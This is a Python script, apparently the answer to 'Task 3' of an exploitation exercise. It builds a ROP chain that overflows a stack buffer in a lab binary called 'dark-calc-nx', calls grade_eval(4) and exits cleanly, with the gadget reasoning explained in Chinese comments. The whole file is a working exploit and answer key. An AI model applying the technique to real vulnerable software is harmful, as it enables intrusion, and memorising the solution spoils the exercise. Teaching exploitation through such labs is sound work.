#!/usr/bin/env python3
"""Task 3: ROP 绕过不可执行栈，调用 `grade_eval(4)`。

`dark-calc-nx` 的栈不可执行、位置随机且为非 PIE，可用的只有 `.text` 中地址
固定的数据。`__libc_csu_init` 的尾声里藏着几个未对齐的 gadget：

    0x401a33  pop %rdi; ret          (0x401a32 处 41 5f 的后半段)
    0x401a34  ret                    栈对齐
    0x401978  grade_eval
    0x4016e0  exit@plt

`input()` 的缓冲区在 `rbp-0x10`，返回地址在 `rbp+8`，所以先填 24 字节，
再依次压入 gadget 地址和参数。`0x401a33` 从栈上取走 4 交给 `%edi`；中间
那个 `ret` 让 `grade_eval` 入口的 `%rsp` 满足 `(rsp+8) % 16 == 0`，否则
`grade_eval` 里的 `printf` 会在 `movaps` 上崩溃。`grade_eval` 返回后再用同一
组 gadget 把 `%edi` 清零并跳到 `exit@plt`，进程以状态码 0 退出。
"""
import struct
import sys

BUFFER_AND_SAVED_RBP = 24  # char expression[16] + saved rbp

POP_RDI_RET = 0x401A33  # __libc_csu_init 尾声中的 5f c3
RET = 0x401A34  # 用于栈对齐的单个 c3
GRADE_EVAL = 0x401978
EXIT_PLT = 0x4016E0


def p64(value):
    return struct.pack("<Q", value)


payload = b"A" * BUFFER_AND_SAVED_RBP
payload += p64(POP_RDI_RET)
payload += p64(4)              # grade_eval 的参数
payload += p64(RET)            # 栈对齐
payload += p64(GRADE_EVAL)
payload += p64(POP_RDI_RET)
payload += p64(0)              # exit(0) 的状态码
payload += p64(RET)            # 栈对齐
payload += p64(EXIT_PLT)

sys.stdout.buffer.write(payload)
